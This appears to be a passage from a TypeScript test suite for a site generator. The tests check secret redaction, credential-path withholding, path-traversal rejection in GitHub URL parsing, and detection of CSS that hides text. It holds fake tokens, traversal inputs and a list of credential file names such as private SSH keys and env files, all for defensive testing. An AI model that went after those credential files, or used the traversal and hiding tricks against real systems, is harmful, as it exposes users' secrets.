    expect(hasSecretInRecord(screened.record)).toBe(false);
    expect(hasSecretInRecord(record)).toBe(true);

    const dirtyCapture: CaptureRecord = {
      contract: 1,
      project: { name: `proj-${secret}`, path: '/tmp/safe-proj', kind: 'folder' },
      revision: null,
      uncommitted: null,
      behindRemote: null,
      capturedAt: '2026-12-26T10:00:00Z',
      captureId: TEST_CAPTURE_ID,
      madeBy: { tool: `cli-${secret}`, provider: `prov-${secret}` },
    };
    const screenedCap = screenCaptureMetadata(dirtyCapture);
    expect(screenedCap.withheldCount).toBe(3);
    expect(screenedCap.capture.project.name).toBe('project-withheld');
    expect(screenedCap.capture.madeBy.tool).toBe('withheld-tool');
    expect(screenedCap.capture.madeBy.provider).toBe('unknown');
    expect(hasSecretInRecord(screenedCap.capture)).toBe(false);

    expect(sanitizeErrorOutput(`Invalid IRI https://user:${secret}@example.invalid`)).not.toContain(secret);
    expect(sanitizeErrorOutput('Normal non-secret multi-clause diagnostic '.repeat(10))).toContain('Normal non-secret');
    const safePayload = sanitizeErrorPayload({ ok: false, error: `bad arg ${secret}`, nested: [`x=${secret}`] });
    expect(JSON.stringify(safePayload)).not.toContain(secret);
  });

  it('enforces strict GitHub repo parsing, shared micro-helpers, expanded credential paths, and shared page-shared helpers', () => {
    expect(parseGitHubRepo('https://github.com/octocat/hello-world.git')).toEqual({ owner: 'octocat', repo: 'hello-world' });
    expect(parseGitHubRepo('git@github.com:a/my.repo.git')).toEqual({ owner: 'a', repo: 'my.repo' });
    expect(parseGitHubRepo('ssh://git@github.com/org-1/app_2')).toEqual({ owner: 'org-1', repo: 'app_2' });
    expect(parseGitHubRepo('https://github.com/../evil')).toBeNull();
    expect(parseGitHubRepo('https://github.com/./evil')).toBeNull();
    expect(parseGitHubRepo('https://github.com/octocat/..')).toBeNull();
    expect(parseGitHubRepo('https://github.com/octocat/.')).toBeNull();
    expect(parseGitHubRepo('https://github.com/octocat/..git')).toBeNull();
    expect(parseGitHubRepo('https://github.com/octocat/.git')).toBeNull();
    expect(parseGitHubRepo('https://github.com/-bad/repo')).toBeNull();
    expect(parseGitHubRepo('https://github.com/bad-/repo')).toBeNull();
    expect(parseGitHubRepo(`https://github.com/${'a'.repeat(40)}/repo`)).toBeNull();

    expect(asNonEmptyString('  hi  ')).toBe('hi');
    expect(asNonEmptyString('   ')).toBeUndefined();
    expect(asNonEmptyString(42)).toBeUndefined();
    expect(escapeRegExp('a.b+c?d[e]')).toBe('a\\.b\\+c\\?d\\[e\\]');
    expect(parseIsoInstant('2026-12-26T10:00:00Z')).toBe(Date.parse('2026-12-26T10:00:00Z'));
    expect(parseIsoInstant('2026-02-29T00:00:00Z')).toBeNull();

    for (const denied of ['AuthKey.p8', 'keys/deploy.ppk', 'credentials', 'config/CREDENTIALS']) {
      expect(isCredentialPath(denied), `${denied} must be withheld`).toBe(true);
    }
    expect(isCredentialPath('docs/credentials-policy.md')).toBe(false);

    expect(SITE_STYLE_CSS).toContain('.figure-svg-empty');
    expect(
      factString(
        { id: 'goal:a', title: 'A', label: 'observed', facts: { kind: { value: 'outcome', label: 'observed' } } },
        'kind',
      ),
    ).toBe('outcome');
    expect(factString({ id: 'goal:a', title: 'A', label: 'observed', facts: {} }, 'kind', 'unknown')).toBe('unknown');

    const liHtml = renderLinkListItem({
      from: 'work:gh/1',
      relation: 'serves',
      to: 'goal:a',
      href: '../polaris/index.html#goal:a',
      title: 'Goal A',
      targetId: 'goal:a',
      label: 'inferred',
      stateText: 'active',
      why: 'Matches goal.',
    });
    expect(liHtml).toContain('data-link="work:gh/1 serves goal:a"');
    expect(liHtml).toContain('<span class="work-state">active</span>');
    expect(liHtml).toContain('<span class="label inferred">inferred</span>');
  });

  it('enforces strict hasOpenWorkEvidence (partial / mixed read+unreadable / null total -> unknown) and missing-page unknown gaps in joinSite', () => {
    const dir = makeTempDir('syzygy-site-strict-gaps-');
    const fixture = makeValidSiteFixture(dir);

    // Partial tracker -> false
    const partialTraj: SurfaceRecord = {
      ...fixture.trajectory,
      sources: [{ id: 'beads', locator: '.beads', status: 'partial', reason: '1 malformed row skipped.' }],
    };
    expect(hasOpenWorkEvidence(partialTraj)).toBe(false);

    // One read tracker + one unreadable tracker -> false
    const mixedTraj: SurfaceRecord = {
      ...fixture.trajectory,
      sources: [
        { id: 'beads', locator: '.beads', status: 'read', readAt: '2026-12-26T10:00:00Z' },
        { id: 'gh-issues', locator: 'gh issues', status: 'unreadable', reason: 'API rate limit.' },
      ],
    };
    expect(hasOpenWorkEvidence(mixedTraj)).toBe(false);
    const mixedGaps = computeGaps(fixture.polaris, fixture.orrery, mixedTraj);
    expect(mixedGaps.find((g) => g.key === 'goals-without-open-work')!.count).toBe('unknown');
    expect(mixedGaps.find((g) => g.key === 'open-work-without-goals')!.count).toBe('unknown');

    // Complete read tracker with null coverage.total -> false
    const nullTotalTraj: SurfaceRecord = {
      ...fixture.trajectory,
      coverage: { shown: 4, total: null, rule: 'capped' },
    };
    expect(hasOpenWorkEvidence(nullTotalTraj)).toBe(false);

    // Missing trajectory/index.html yields unknown work gaps in joinSite (Codex E23).
    fs.unlinkSync(path.join(dir, 'trajectory', 'index.html'));
    const joinedMissingPage = joinSite(dir);
    expect(joinedMissingPage.ok).toBe(true);
    if (!joinedMissingPage.ok) return;
    const gwp = joinedMissingPage.gaps.find((g) => g.key === 'goals-without-parts')!;
    const gwow = joinedMissingPage.gaps.find((g) => g.key === 'goals-without-open-work')!;
    const owwg = joinedMissingPage.gaps.find((g) => g.key === 'open-work-without-goals')!;
    expect(gwp.count).toBe(1);
    expect(gwow.count).toBe('unknown');
    expect(gwow.unknownReason).toContain('trajectory/index.html');
    expect(owwg.count).toBe('unknown');
    expect(owwg.total).toBe('unknown');
    expect(owwg.unknownReason).toContain('trajectory/index.html');
  });

  it('refuses copied capture inside plain-folder <project>/copy on joinSite (Codex E5), exposes typed surface read states, screens sibling secrets, validates providers stages, and reports headline/coverage/source changes in diffSites', () => {
    const scratch = makeTempDir('syzygy-site-copy-refuse-');
    const plainProj = path.join(scratch, 'plain-proj');
    const copyOut = path.join(plainProj, 'copy');
    fs.mkdirSync(copyOut, { recursive: true });
    const fixture = makeValidSiteFixture(makeTempDir('syzygy-site-src-'), {
      capture: {
        contract: SITE_CONTRACT_VERSION,
        project: { name: 'plain-proj', path: plainProj, kind: 'folder' },
        revision: null,
        uncommitted: null,
        behindRemote: null,
        capturedAt: '2026-12-26T10:00:00Z',
        captureId: TEST_CAPTURE_ID,
        madeBy: { tool: 'syzygy', provider: 'none' },
      },
    });
    // Copy data/*.json inside <project>/copy/data and invoke standalone joinSite: MUST refuse with exit 2 BEFORE writing index.html!
    writeJsonAtomic(path.join(copyOut, 'data', 'capture.json'), fixture.capture);
    writeJsonAtomic(path.join(copyOut, 'data', 'polaris.json'), fixture.polaris);
    writeJsonAtomic(path.join(copyOut, 'data', 'orrery.json'), fixture.orrery);
    writeJsonAtomic(path.join(copyOut, 'data', 'trajectory.json'), fixture.trajectory);

    const auth = authorizeSiteWriteRoot(copyOut, plainProj);
    expect(auth.ok).toBe(false);
    const refusedJoin = joinSite(copyOut);
    expect(refusedJoin.ok).toBe(false);
    if (!refusedJoin.ok) {
      expect(refusedJoin.exitCode).toBe(2);
    }
    expect(fs.existsSync(path.join(copyOut, 'index.html'))).toBe(false);

    // Typed surface read states: missing, invalid, revision-mismatch, and SEC-5 screening in readSiblingSurface.
    const typedDir = makeTempDir('syzygy-site-typed-');
    const expectedCap = { revision: REV, captureId: TEST_CAPTURE_ID };
    expect(readTypedSurfaceRecord(typedDir, 'polaris', expectedCap).status).toBe('missing');
    writeFileAtomic(path.join(typedDir, 'data', 'polaris.json'), '{ bad json');
    expect(readTypedSurfaceRecord(typedDir, 'polaris', expectedCap).status).toBe('invalid');
    writeJsonAtomic(path.join(typedDir, 'data', 'polaris.json'), { ...fixture.polaris, revision: 'b'.repeat(40) });
    expect(readTypedSurfaceRecord(typedDir, 'polaris', expectedCap).status).toBe('revision-mismatch');

    const secret = 'ghp_SecretTokenValue1234567890abcd';
    writeJsonAtomic(path.join(typedDir, 'data', 'polaris.json'), {
      ...fixture.polaris,
      revision: REV,
      entities: fixture.polaris.entities.map((e, i) => (i === 0 ? { ...e, title: `Leak ${secret}` } : e)),
    });
    const sibScreened = readSiblingSurface(typedDir, 'polaris', expectedCap);
    expect(sibScreened.status).toBe('ok');
    expect(sibScreened.record).not.toBeNull();
    expect(JSON.stringify(sibScreened.record)).not.toContain(secret);

    // providers.ts strict stage validation (Codex W3)
    const provRoot = makeTempDir('syzygy-site-prov-strict-');
    const writeProv = (surfaces: unknown): void => {
      writeJsonAtomic(path.join(provRoot, '.agents', 'skills', 'syzygy', 'references', 'providers.json'), {
        contract: 1,
        updatedAt: '2026-12-26',
        surfaces,
      });
    };
    const validBase = {
      platform: { mode: 'adapter', stages: ['launch', 'join', 'check'], optIn: false },
      polaris: { mode: 'adapter', stages: ['record', 'page'], optIn: false },
      orrery: { mode: 'adapter', stages: ['record', 'link', 'page'], optIn: false },
      trajectory: { mode: 'adapter', stages: ['record', 'link', 'page', 'export-v02'], optIn: false },
    };
    expect(inspectProviders(provRoot).ok).toBe(false);
    writeProv({ ...validBase, polaris: { mode: 'adapter', stages: [123], optIn: false } });
    expect(inspectProviders(provRoot).ok).toBe(false);
    writeProv({ ...validBase, polaris: { mode: 'adapter', stages: ['record', 'bogus-stage'], optIn: false } });
    expect(inspectProviders(provRoot).ok).toBe(false);
    writeProv({ ...validBase, polaris: { mode: 'adapter', stages: [], optIn: false } });
    expect(inspectProviders(provRoot).ok).toBe(false);
    writeProv(validBase);
    expect(inspectProviders(provRoot).ok).toBe(true);

    // diff.ts headlineChanged, coverageChanged, and sourceStatusChanges (and read-only diff works on copied dir!).
    const diffA = makeTempDir('syzygy-site-diff-a-');
    const diffB = makeTempDir('syzygy-site-diff-b-');
    const fixA = makeValidSiteFixture(diffA);
    makeValidSiteFixture(diffB, {
      polaris: {
        ...fixA.polaris,
        headline: { text: 'Updated desired outcome.', label: 'observed', sources: ['readme#L1'] },
        coverage: { shown: 5, total: 6, rule: 'top goals' },
        sources: [
          { id: 'readme', locator: 'README.md', status: 'read' },
          { id: 'roadmap', locator: 'ROADMAP.md', status: 'read' },
        ],
      },
    });
    const diffRes = diffSites(diffA, diffB);
    expect(diffRes.ok).toBe(true);
    if (!diffRes.ok) return;
    expect(diffRes.surfaces.polaris.headlineChanged).toBe(true);
    expect(diffRes.surfaces.polaris.coverageChanged).toBe(true);
    expect(diffRes.surfaces.polaris.sourceStatusChanges).toEqual([
      { id: 'roadmap', beforeStatus: 'absent', afterStatus: 'read' },
    ]);
    expect(diffRes.surfaces.orrery.headlineChanged).toBe(false);
    expect(diffRes.surfaces.orrery.sourceStatusChanges).toEqual([]);
  });
});

describe('ASR Round 3 Stage 3A regressions: SEC-5 admission, captureId, source provenance, evidence completeness, diff parity, credential paths, and providers scope', () => {
  it('reconstructs CaptureRecord and SurfaceRecord without raw spreads, screens readAt/sha256/project.path/percent-encoded secrets, and gates payloads via admitPublicPayload (E2, E3)', () => {
    const secret = 'ghp_SecretTokenValue1234567890abcd';
    const encodedSecret = 'ghp%5FSecretTokenValue1234567890abcd';

    const rawCaptureWithExtras = {
      contract: SITE_CONTRACT_VERSION,
      project: { name: `proj-${encodedSecret}`, path: `/tmp/${secret}/repo`, kind: 'folder' as const },
      revision: null,
      uncommitted: null,
      behindRemote: null,
      capturedAt: '2026-12-26T10:00:00Z',
      captureId: secret,
      madeBy: { tool: 'syzygy', provider: 'none' },
      leakedExtraField: secret,
    } as unknown as CaptureRecord;

    const screenedCap = screenCaptureMetadata(rawCaptureWithExtras);
    expect(screenedCap.capture.project.name).toBe('project-withheld');
    expect(screenedCap.capture.project.path).toBe('path-withheld');
    expect(screenedCap.capture.captureId).toMatch(/^capture-withheld-[0-9a-f]{8}$/u);
    expect('leakedExtraField' in (screenedCap.capture as unknown as Record<string, unknown>)).toBe(false);
    expect(findSecretPathsInRecord(screenedCap.capture)).toEqual([]);

    const rawSurfaceWithExtras = {
      contract: SITE_CONTRACT_VERSION,
      surface: 'trajectory' as const,
      revision: REV,
      captureId: 'gen-1234',
      headline: { text: 'Safe headline.', label: 'observed', sources: ['beads'], rogueHeadline: secret },
      sources: [
        {
          id: 'beads',
          locator: 'Beads tracker (bd)',
          status: 'read',
          readAt: secret,
          sha256: encodedSecret,
          rogueSource: secret,
        },
      ],
      coverage: {
        shown: 1,
        total: 1,
        rule: 'all',
        leftOut: [{ what: `item ${encodedSecret}`, why: 'too old' }],
        rogueCov: secret,
      },
      entities: [
        {
          id: 'work:bd/1',
          title: 'Clean task',
          label: 'observed',
          sources: ['beads'],
          facts: { state: 'active', note: `see ${encodedSecret}` },
          rogueEntity: secret,
        },
      ],
      links: [],
      disagreements: [],
      unknowns: [],
      rogueRoot: secret,
    } as unknown as SurfaceRecord;

    const screenedSurf = screenSurfaceRecord(rawSurfaceWithExtras);
    expect(screenedSurf.withheldCount).toBeGreaterThanOrEqual(4);
    expect(screenedSurf.record.sources[0]!.readAt).toBeUndefined();
    expect(screenedSurf.record.sources[0]!.sha256).toBeUndefined();
    expect('rogueRoot' in (screenedSurf.record as unknown as Record<string, unknown>)).toBe(false);
    expect('rogueSource' in (screenedSurf.record.sources[0] as unknown as Record<string, unknown>)).toBe(false);
    expect(findSecretPathsInRecord(screenedSurf.record)).toEqual([]);

    const admittedOk = admitPublicPayload(screenedSurf.record, 'trajectory');
    expect(admittedOk.ok).toBe(true);
    const admittedBad = admitPublicPayload({ nested: { token: encodedSecret } }, 'test');
    expect(admittedBad.ok).toBe(false);
    if (!admittedBad.ok) {
      expect(admittedBad.paths).toEqual(['test.nested.token']);
      expect(JSON.stringify(admittedBad.paths)).not.toContain(secret);
    }
  });

  it('validates captureId, source readAt/sha256, Git uncommitted:null, and capture-mismatch in readValidatedSurfaceRecord & checkSite (E6, E18, E19)', () => {
    const baseCap = {
      contract: 1,
      project: { name: 'demo', path: '/tmp/demo', kind: 'git' },
      revision: REV,
      uncommitted: null,
      behindRemote: 0,
      capturedAt: '2026-12-26T10:00:00Z',
      captureId: 'abc123._:-99',
      madeBy: { tool: 'syzygy', provider: 'none' },
    };
    expect(validateCaptureRecord(baseCap).ok).toBe(true);
    expect(validateCaptureRecord({ ...baseCap, captureId: '' }).ok).toBe(false);
    expect(validateCaptureRecord({ ...baseCap, captureId: 'x'.repeat(129) }).ok).toBe(false);
    expect(validateCaptureRecord({ ...baseCap, captureId: 'bad space' }).ok).toBe(false);

    const baseSurf = {
      contract: 1,
      surface: 'polaris',
      revision: REV,
      captureId: 'abc123._:-99',
      headline: { text: 'Ok.', label: 'observed', sources: ['readme'] },
      sources: [{ id: 'readme', locator: 'README.md', status: 'read', readAt: '2026-12-26T10:00:00Z', sha256: 'a'.repeat(64) }],
      coverage: { shown: 0, total: 0, rule: 'all' },
      entities: [],
      links: [],
      disagreements: [],
      unknowns: [],
    };
    expect(validateSurfaceRecord(baseSurf, 'polaris').ok).toBe(true);
    expect(validateSurfaceRecord({ ...baseSurf, captureId: 'bad/id' }, 'polaris').ok).toBe(false);
    expect(
      validateSurfaceRecord(
        { ...baseSurf, sources: [{ id: 'readme', locator: 'README.md', status: 'read', readAt: '2026-02-29T00:00:00Z' }] },
        'polaris',
      ).ok,
    ).toBe(false);
    expect(
      validateSurfaceRecord(
        { ...baseSurf, sources: [{ id: 'readme', locator: 'README.md', status: 'read', sha256: 'not-hex' }] },
        'polaris',
      ).ok,
    ).toBe(false);

    // Git capture with uncommitted: null renders explicit unknown label in shell and disclosure box.
    const gitNullHtml = renderPageShell({
      capture: baseCap as CaptureRecord,
      page: 'front',
      title: 'Demo',
      assetPrefix: '.',
      bodyHtml: '<p data-headline>Ok <span class="label observed">observed</span></p>',
    });
    expect(gitNullHtml).toContain('Capture ID: <code>abc123._:-99</code>');
    expect(gitNullHtml).toContain('Uncommitted excluded: <span class="label unknown">unknown</span>');

    // capture-mismatch detection via readValidatedSurfaceRecord & readSiblingSurface
    const dir = makeTempDir('syzygy-site-capid-');
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), { ...baseSurf, captureId: 'old-gen-1' });
    const readRes = readValidatedSurfaceRecord(dir, 'polaris', { revision: REV, captureId: 'new-gen-2' });
    expect(readRes.status).toBe('capture-mismatch');
    const sibRes = readSiblingSurface(dir, 'polaris', { revision: REV, captureId: 'new-gen-2' });
    expect(sibRes.status).toBe('capture-mismatch');
    expect(formatSiblingUnavailableReason('Polaris', sibRes)).toContain('different capture generation');

    // Folder mode missing sha256 fails Check 5 (E18)
    const folderDir = makeTempDir('syzygy-site-folder-prov-');
    const folderCap: CaptureRecord = {
      contract: 1,
      project: { name: 'plain', path: path.join(path.dirname(folderDir), `${path.basename(folderDir)}-src`), kind: 'folder' },
      revision: null,
      uncommitted: null,
      behindRemote: null,
      capturedAt: '2026-12-26T10:00:00Z',
      captureId: TEST_CAPTURE_ID,
      madeBy: { tool: 'syzygy', provider: 'none' },
    };
    const fix = makeValidSiteFixture(folderDir, { capture: folderCap });
    expect(checkSite(folderDir).passed).toBe(true);
    writeJsonAtomic(path.join(folderDir, 'data', 'polaris.json'), {
      ...fix.polaris,
      sources: fix.polaris.sources.map((s) => (s.id === 'readme' ? { id: s.id, locator: s.locator, status: s.status } : s)),
    });
    const provCheck = checkSite(folderDir);
    expect(provCheck.passed).toBe(false);
    expect(provCheck.checks.find((c) => c.id === 5)!.passed).toBe(false);

    // Check 5 never echoes secret material when HTML/CSS secret scan fails (E19)
    const leakDir = makeTempDir('syzygy-site-html-leak-');
    makeValidSiteFixture(leakDir);
    const leakToken = 'ghp_NeverEchoSecretInCheck5Output1234';
    fs.appendFileSync(path.join(leakDir, 'assets', 'shell.html'), `\n<!-- ${leakToken} -->\n`);
    const leakReport = checkSite(leakDir);
    expect(leakReport.passed).toBe(false);
    const c5 = leakReport.checks.find((c) => c.id === 5)!;
    expect(c5.passed).toBe(false);
    expect(c5.failures.join('\n')).toContain('assets/shell.html');
    expect(c5.failures.join('\n')).not.toContain(leakToken);
  });

  it('centralizes evidence completeness (sec5-screening, not-attempted, unaligned Orrery snapshot, truthful incomplete copy) and brings diffSites into parity with joinSite (R3-ENG-B1, R3-3, E10, E11, E13, W4)', () => {
    expect(NON_TRACKER_SOURCE_IDS.has('git-log')).toBe(true);
    expect(NON_TRACKER_SOURCE_IDS.has('sec5-screening')).toBe(true);
    expect(INCOMPLETE_TRACKER_STATUSES.has('not-attempted')).toBe(true);
    expect(compareLinks({ from: 'a', relation: 'r', to: '1' }, { from: 'a', relation: 'r', to: '2' })).toBe(-1);

    const dir = makeTempDir('syzygy-site-evidence-');
    const base = makeValidSiteFixture(dir);

    // 1. sec5-screening with status: 'withheld' does NOT invalidate complete open-work evidence (R3-ENG-B1).
    const trajWithSec5: SurfaceRecord = {
      ...base.trajectory,
      sources: [
        { id: 'beads', locator: 'Beads tracker (bd)', status: 'read', readAt: '2026-12-26T10:01:00Z' },
        { id: 'sec5-screening', locator: 'SEC-5 screening', status: 'withheld', reason: '1 field redacted.' },
      ],
    };
    expect(assessTrajectoryOpenWorkEvidence(trajWithSec5)).toEqual({ kind: 'complete' });
    expect(hasOpenWorkEvidence(trajWithSec5)).toBe(true);

    // 2. not-attempted tracker alongside read tracker -> incomplete, unknown gaps (Claude R3-3).
    const trajWithSkipped: SurfaceRecord = {
      ...base.trajectory,
      sources: [
        { id: 'beads', locator: 'Beads tracker (bd)', status: 'read', readAt: '2026-12-26T10:01:00Z' },
        { id: 'gh-issues', locator: 'GitHub issues (gh)', status: 'not-attempted', reason: 'Skipped.' },
      ],
    };
    const skippedAvail = assessTrajectoryOpenWorkEvidence(trajWithSkipped);
    expect(skippedAvail.kind).toBe('incomplete');
    if (skippedAvail.kind === 'incomplete') {
      expect(skippedAvail.reason).toContain('gh-issues: not-attempted');
      expect(skippedAvail.reason).not.toContain('No open-work tracker was read');
    }
    expect(hasOpenWorkEvidence(trajWithSkipped)).toBe(false);

    // 3. Partial/unreadable tracker renders truthful incomplete copy on trajectory & polaris pages (never "No open-work tracker was read").
    const trajPartial: SurfaceRecord = {
      ...base.trajectory,
      sources: [
        { id: 'beads', locator: 'Beads tracker (bd)', status: 'read', readAt: '2026-12-26T10:01:00Z' },
        { id: 'gh-prs', locator: 'GitHub pull requests (gh)', status: 'unreadable', reason: 'gh auth required.' },
      ],
      entities: [],
      links: [],
      headline: { text: 'Open work count is unknown.', label: 'unknown', reason: 'gh-prs unreadable.' },
      coverage: { shown: 0, total: null, rule: 'all' },
    };
    writeJsonAtomic(path.join(dir, 'data', 'trajectory.json'), trajPartial);
    const trajRendered = renderTrajectoryPage(dir);
    expect(trajRendered.ok).toBe(true);
    if (trajRendered.ok) {
      const html = fs.readFileSync(trajRendered.pagePath, 'utf8');
      expect(html).toContain('Open-work tracker coverage is incomplete (gh-prs: unreadable).');
      expect(html).not.toContain('No open-work tracker was read');
      expect(html).not.toContain('No open-work issue tracker was read');
    }
    const polRendered = renderPolarisPage(dir);
    expect(polRendered.ok).toBe(true);
    if (polRendered.ok) {
      const html = fs.readFileSync(polRendered.pagePath, 'utf8');
      expect(html).toContain('Open-work tracker coverage is incomplete (gh-prs: unreadable).');
      expect(html).not.toContain('Trajectory had no read or partial open-work tracker source');
    }

    // 4. Unaligned Orrery snapshot (headline unknown or orrery-snapshot partial) yields unaligned availability & unknown gaps (Codex E10).
    const unalignedOrrery: SurfaceRecord = {
      ...base.orrery,
      headline: { text: '2 parts from unaligned snapshot.', label: 'unknown', reason: 'Snapshot revision does not match pinned Git commit.' },
      sources: [{ id: 'orrery-snapshot', locator: 'snap.json', status: 'partial', reason: 'Snapshot revision does not match pinned Git commit.' }],
    };
    expect(assessPolarisEvidence(base.polaris)).toEqual({ kind: 'complete' });
    const orrAvail = assessOrreryEvidence(unalignedOrrery);
    expect(orrAvail.kind).toBe('unaligned');
    const unalignedGaps = computeGaps(base.polaris, unalignedOrrery, base.trajectory);
    expect(unalignedGaps.find((g) => g.key === 'goals-without-parts')!.count).toBe('unknown');
    expect(unalignedGaps.find((g) => g.key === 'parts-without-goals')!.count).toBe('unknown');
    expect(unalignedGaps.find((g) => g.key === 'goals-without-parts')!.unknownReason).toContain('Snapshot revision does not match');

    // 5. diffSites screens contaminated retained headlines/titles before diffing, tracks leftOut changes, and respects missing pages (E3, E13).
    const secret = 'ghp_DiffRetainedSecretValue1234567890';
    const dA = makeTempDir('syzygy-site-diff3-a-');
    const dB = makeTempDir('syzygy-site-diff3-b-');
    const fA = makeValidSiteFixture(dA);
    makeValidSiteFixture(dB, {
      polaris: {
        ...fA.polaris,
        headline: { text: `Leaked ${secret}`, label: 'observed', sources: ['readme#L1'] },
        coverage: {
          ...fA.polaris.coverage,
          leftOut: [{ what: '2 archived docs', why: 'Historical only.' }],
        },
      },
    });
    fs.unlinkSync(path.join(dB, 'trajectory', 'index.html'));
    const dRes = diffSites(dA, dB);
    expect(dRes.ok).toBe(true);
    if (dRes.ok) {
      expect(JSON.stringify(dRes)).not.toContain(secret);
      expect(dRes.surfaces.polaris.coverageChanged).toBe(true);
      expect(dRes.surfaces.polaris.coverageChange?.afterLeftOut).toEqual([
        { what: '2 archived docs', why: 'Historical only.' },
      ]);
      // Missing trajectory/index.html in site B makes afterCount unknown (parity with joinSite).
      const gwow = dRes.gaps.find((g) => g.key === 'goals-without-open-work')!;
      expect(gwow.afterCount).toBe('unknown');
      expect(gwow.countDelta).toBe('unknown');
    }

    // 6. Credential path refinements (*.env.*, *.tfvars.json withheld; SSH public keys *.pub allowed).
    expect(isCredentialPath('prod.env.local')).toBe(true);
    expect(isCredentialPath('config/staging.env.production')).toBe(true);
    expect(isCredentialPath('infra/prod.tfvars.json')).toBe(true);
    expect(isCredentialPath('prod.env.example')).toBe(false);
    expect(isCredentialPath('keys/id_rsa.pub')).toBe(false);
    expect(isCredentialPath('id_ed25519.pub')).toBe(false);
    expect(isCredentialPath('keys/id_rsa')).toBe(true);

    // 7. inspectProviders clearly distinguishes registry declaration validation from runtime executability (W4).
    const provDir = makeTempDir('syzygy-site-prov-w4-');
    writeJsonAtomic(path.join(provDir, '.agents', 'skills', 'syzygy', 'references', 'providers.json'), {
      contract: 1,
      updatedAt: '2026-12-26',
      surfaces: {
        platform: { mode: 'adapter', stages: ['launch', 'join', 'check'], optIn: false },
        polaris: { mode: 'adapter', stages: ['record', 'page'], optIn: false },
        orrery: { mode: 'adapter', stages: ['record', 'link', 'page'], optIn: false },
        trajectory: { mode: 'adapter', stages: ['record', 'link', 'page', 'export-v02'], optIn: false },
      },
    });
    const provRes = inspectProviders(provDir);
    expect(provRes.ok).toBe(true);
    if (provRes.ok) {
      expect(provRes.inspectionScope).toContain('Registry validation only');
      expect(provRes.inspectionScope).toContain('does not execute adapters');
    }
  });
});

describe('ASR Round 4 Stage 4A regressions: shared CSS/HTML scanner, monotonic required captureId, page freshness, complete evidence assessors, and hardened Checks 1/4/5/6', () => {
  it('parses CSS linearly with brace-depth skipping of @media/@supports/@keyframes, unwraps @layer, supports :not(...) and all 9 hiding declarations (E12, D1, R4-ENG-A1)', () => {
    expect(stripCssCommentsLinear('/* comment */ .a { content: "/* keep */"; display: none; }')).toBe(
      '  .a { content: "/* keep */"; display: none; }',
    );

    // All 9 hiding declaration classes detected
    const hiddenDecls = [
      'display: none',
      'visibility: hidden',
      'visibility: collapse',
      'opacity: 0',
      'opacity: 0.00 !important',
      'clip-path: inset(100%)',
      'font-size: 0px',
      'font-size: 0',
      'transform: scale(0)',
      'transform: scale3d(0, 1, 1)',
      'color: transparent',
      'color: rgba(12, 34, 56, 0.0)',
      'height: 0; overflow: hidden',
      'max-width: 0rem; overflow-x: clip',
      'clip: rect(0, 0, 0, 0)',
      'left: -9999px',
      'top: -1200em',
      'text-indent: -999px',
    ];
    for (const decl of hiddenDecls) {
      expect(hasCssHideDeclaration(decl), `expected hiding declaration: ${decl}`).toBe(true);
      expect(isInlineHiddenStyle(decl), `expected inline hidden style: ${decl}`).toBe(true);
    }

    // Legitimate non-hiding declarations stay clean
    const safeDecls = [
      'display: block; visibility: visible; opacity: 0.8',
      'font-size: 0.9rem; color: #14191f',
      'background-color: transparent; border: 0; min-width: 0',
      'height: 100px; overflow: hidden',
      'left: -4px; transform: scale(1)',
    ];
    for (const decl of safeDecls) {
      expect(hasCssHideDeclaration(decl), `unexpected hiding match: ${decl}`).toBe(false);
    }

    // Brace-depth parser skips @media/@supports/@keyframes while collecting @layer & :not(...) rules
    const css = `
      @media print { .entity { display: none; } figure { display: none; } }
      @supports (display: grid) { [data-gap] { visibility: hidden; } }
      @keyframes fade { from { opacity: 0; } to { opacity: 1; } }
      @layer overrides { article.entity:not(.keep) { transform: scale(0); } }
      a:hover { opacity: 0; }
    `;
    const rules = extractUnconditionalCssHidingRules(css, 'test.css');
    expect(rules.map((r) => r.rawSelector)).toEqual(['article.entity:not(.keep)']);

    const entityNode = {
      tag: 'article',
      id: 'goal:x',
      classes: ['entity'],
      attrs: new Map([
        ['class', 'entity'],
        ['id', 'goal:x'],
      ]),
    };
    const keptNode = {
      tag: 'article',
      id: 'goal:y',
      classes: ['entity', 'keep'],
      attrs: new Map([
        ['class', 'entity keep'],
        ['id', 'goal:y'],
      ]),
    };
    expect(findMatchingHidingRule([entityNode], rules)?.rawSelector).toBe('article.entity:not(.keep)');
    expect(findMatchingHidingRule([keptNode], rules)).toBeNull();

    // Shared visible-text accumulator excludes directly hidden and CSS-rule-hidden segments
    const hiddenByClassRule = extractUnconditionalCssHidingRules('.sneaky { color: transparent; }', 'assets/style.css');
    const sneakyNode = { tag: 'span', id: undefined, classes: ['sneaky'], attrs: new Map([['class', 'sneaky']]) };
    const plainNode = { tag: 'p', id: undefined, classes: [], attrs: new Map() };
    expect(
      computeVisibleText(
        [
          { text: '1', directlyHidden: true, ancestors: [plainNode] },
          { text: ' / ', directlyHidden: false, ancestors: [plainNode] },
          { text: '2', directlyHidden: false, ancestors: [plainNode, sneakyNode] },
        ],
        hiddenByClassRule,
      ),
    ).toBe('/');
  });

  it('produces 4 strictly distinct monotonic gen-1..gen-4 captureIds at the exact same timestamp and stays deterministic under fixed clock (E1)', async () => {
    const scratch = makeTempDir('syzygy-site-monotonic-');
    const proj = path.join(scratch, 'plain-proj');
    const out = path.join(scratch, 'site-out');
    writeFileAtomic(path.join(proj, 'README.md'), '# Demo\n\nMonotonic capture IDs.\n');

    const fixedNow = (): string => '2026-12-27T12:00:00Z';
    const ids: string[] = [];
    for (let i = 1; i <= 4; i += 1) {
      const res = await launchSite({ project: proj, out, allowFolder: true, now: fixedNow });
      expect(res.ok).toBe(true);
      if (!res.ok) return;
      expect(res.capture.captureId).toMatch(new RegExp(`^gen-${i}-[0-9a-f]{12}$`, 'u'));
      ids.push(res.capture.captureId);
    }
    expect(new Set(ids).size).toBe(4);

    // Determinism check: a second clean output dir under the exact same fixed clock yields the exact same gen-1..gen-4 sequence.
    const out2 = path.join(scratch, 'site-out-2');
    const ids2: string[] = [];
    for (let i = 1; i <= 4; i += 1) {
      const res = await launchSite({ project: proj, out: out2, allowFolder: true, now: fixedNow });
      expect(res.ok).toBe(true);
      if (!res.ok) return;
      ids2.push(res.capture.captureId);
    }
    expect(ids2).toEqual(ids);
  });

  it('requires captureId on capture.json and all surface records, and rejects stale surface pages in joinSite, diffSites, and Check 1 (E2, E3)', () => {
    // Missing captureId rejected by validators
    const dir = makeTempDir('syzygy-site-req-capid-');
    const fix = makeValidSiteFixture(dir);
    const capWithoutId = { ...(fix.capture as unknown as Record<string, unknown>) };
    delete capWithoutId['captureId'];
